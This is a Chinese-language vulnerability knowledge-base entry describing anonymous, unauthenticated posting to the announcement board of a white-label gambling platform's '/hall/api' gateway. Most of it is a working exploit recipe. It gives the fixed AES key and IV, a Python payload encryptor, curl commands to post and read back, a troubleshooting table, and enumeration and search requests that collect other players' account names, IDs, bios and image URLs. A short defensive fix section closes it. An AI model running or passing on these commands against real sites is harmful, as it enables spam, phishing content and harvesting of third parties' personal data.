# WG-lobby 系白标资金盘：公告广场 postArticle 未授权写入（匿名发帖）

产品族：WG-lobby 系白标资金盘 / 白标赌场（`/hall/api` 网关，siteCode 白标，rolldown+Vite SPA，AES-128-CBC 固定信封）。
缺陷：message 模块的公告广场**写接口**与读接口一样，只校验站点头 + 一个公开 staticToken，**完全不校验登录态**。

相关条目：读侧 `homePage/all/search` 见 kb `wg-lobby-系白标资金盘-hall-api-message-publicityplaza-all-homepa`（id=733）；
固定信封常量与 k1 派生见 kb `wg-lobby-hall-member-listaccount-sessionkey-idor`（id=726）。

## 前置条件

- `/hall` 前缀可达（源站 IP 直连或同池落地域名均可）。
- 站点头：`siteCode: <租户号>` + `currency: <该租户启用币种>`（资金盘常见 `USDT`）。
- 一个**公开** staticToken：匿名 `GET /hall/api/gohal/getSysInfo?os_type=4` 的 `data.token`，平台级共享、前端 bundle 里也能取到，**不是用户凭据**。
- 不需要：账号、Cookie、Authorization、device、x-object-id、session_key。
- 本机有系统代理时必须绕过：`curl --noproxy '*'` / `requests.Session().trust_env = False`。走代理会拿到代理页，造成「200 但内容是 HTML」的假阳性。

## 信封常量（公开）

```
k1  = 46233ef7d5e864a0        # 匿名 staticToken 对应的固定 key；派生式 k1 = md5(token + md5hex(token))[2:18]
IV  = 5421698523412578        # 固定
mode = AES-128-CBC / PKCS7 / base64
头   = siteCode / currency / token:<staticToken> / x-version:9 / x-data-mode:chipher / Content-Type:text/plain
```

## 1) 匿名发帖

```bash
HOST='https://<TARGET>'; SITE='101'; CUR='USDT'; TOKEN='<STATIC_TOKEN>'

BODY=$(python3 - <<'PY'
import base64, json
from Crypto.Cipher import AES
raw = json.dumps({"content": "kb-probe-1 <b>tag</b>"}, separators=(",", ":")).encode()
p = 16 - len(raw) % 16
raw += bytes([p]) * p
print(base64.b64encode(AES.new(b"46233ef7d5e864a0", AES.MODE_CBC,
                               b"5421698523412578").encrypt(raw)).decode())
PY
)

curl -sk --noproxy '*' --http1.1 \
  -X POST "$HOST/hall/api/message/publicityPlaza/user/postArticle" \
  -H "siteCode: $SITE" -H "currency: $CUR" -H "token: $TOKEN" \
  -H 'x-version: 9' -H 'x-data-mode: chipher' -H 'Content-Type: text/plain' \
  --data-binary "$BODY"
```

实测回显：

```http
HTTP/1.1 200 OK
{"status":true,"msg":""}
```

> 注意：**写接口判据是 `status:true`，不是 `code=1`**（读接口用 `code=1`）。只有 200 不算成立，必须回读。

## 2) 立刻回读确认落库

```bash
curl -sk --noproxy '*' --http1.1 \
  -X POST "$HOST/hall/api/message/publicityPlaza/homePage" \
  -H "siteCode: $SITE" -H "currency: $CUR" -H "token: $TOKEN" \
  -H 'x-version: 9' -H 'Content-Type: text/plain' \
  --data-binary '{}'
```

该 message 模块的响应是**明文 JSON**（实测 homePage 约 60KB），`data[]` 中可直接看到刚提交的 content：

```json
{"code":1,"data":{"publisher":{"id":5790053,"account":"guest_58839658", "...":"..."},
 "data":[{"id":6240273,"content":"kb-probe-2","publisherID":5790053,
          "useridx":699149717,"account":"guest_58839658"},
         {"id":6570273,"content":"kb-probe-1 <b>tag</b>","publisherID":5790053}]}}
```

作者被服务端归到**预置游客账号**（提交方本来就没有账号）。

## 3) 成立判据（三条同时满足）

1. 写请求 200 且 `status=true`，全程零 Cookie / 零 Authorization / 零登录态；
2. 回读 `homePage`（或 `all`）列表出现该 content，且 `id` 递增（已持久化）；
3. 作者字段为服务端预置游客（`guest_*` / 固定 publisherID），而非提交方可控字段。

## 4) 读侧放大（可选）

```bash
# 分页枚举全部帖子
curl -sk --noproxy '*' -X POST "$HOST/hall/api/message/publicityPlaza/all" \
  -H "siteCode: $SITE" -H "currency: $CUR" -H "token: $TOKEN" \
  -H 'x-version: 9' -H 'Content-Type: text/plain' --data-binary '{"page":1,"size":30}'
# 关键词检索（实测约 76KB，含他人 useridx/account/nickname 与图片 URL）
curl -sk --noproxy '*' -X POST "$HOST/hall/api/message/publicityPlaza/search" \
  -H "siteCode: $SITE" -H "currency: $CUR" -H "token: $TOKEN" \
  -H 'x-version: 9' -H 'Content-Type: text/plain' --data-binary '{"keyword":"6"}'
```

匿名读侧可拿到第三方真实玩家的 `useridx/account/nickname/bio` 及 `.../publicityplaza/upload/<useridx>_<yyyymmddHHMMSS.mmm>.jpg` 图片 URL（文件名内嵌 useridx）。完整判据与边界见 id=733。

## 5) 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 200 但返回 HTML / 代理页 | 走了系统代理，需 `--noproxy '*'` / `trust_env=False` |
| 415 / 空体 / 410099 | 缺 `x-data-mode: chipher`、`Content-Type: text/plain`、`x-version: 9`，或 currency 不是该租户启用币种 |
| 解密失败 / 参数异常 | key 不是该 token 对应的 k1（固定 `46233ef7d5e864a0` 仅对匿名 staticToken）；IV 必须 16 字节、PKCS7 补齐、整体 base64 |
| 回读列表没有 | 打到另一个租户的广场空间（siteCode 与落地域/网关不匹配），或写请求实际未成功 |

## 6) 边界（别过度定性）

- **不能伪造作者**：body 追加 `useridx:0` / `account:PG677` / `publisherID:0` / `nickname:PG677` 后回读作者仍是预置游客号，写侧无身份注入。
- **不是存储型 XSS**：`<b>`/`<a>` 原样存储，但 `<img src=x onerror="...">` 回读被清洗为 `<img src>`，事件属性被过滤。
- **不通向账号接管/资金**：广场 `useridx` 属独立用户空间，在 `memberInfo` 等会员接口中解析不到（多租户实测均查无），不能当会员 ID 去撞 PII / 余额 / 提现。
- 本条的产出是：**匿名内容写入**（广告、钓鱼、伪造官方公告的载体，可持久化并公开展示）+ 与读侧叠加的**社交画像收割**。

## 7) 修复建议（防守方）

- 发帖/发布类接口强制登录并校验会话归属，禁止仅凭公开 staticToken 放行写操作；
- 把公告广场的公开 staticToken 与用户态 token 区分开，写接口不认 staticToken；
- 内容侧仍应保留 HTML 白名单清洗（当前事件属性已清洗，标签未清洗）。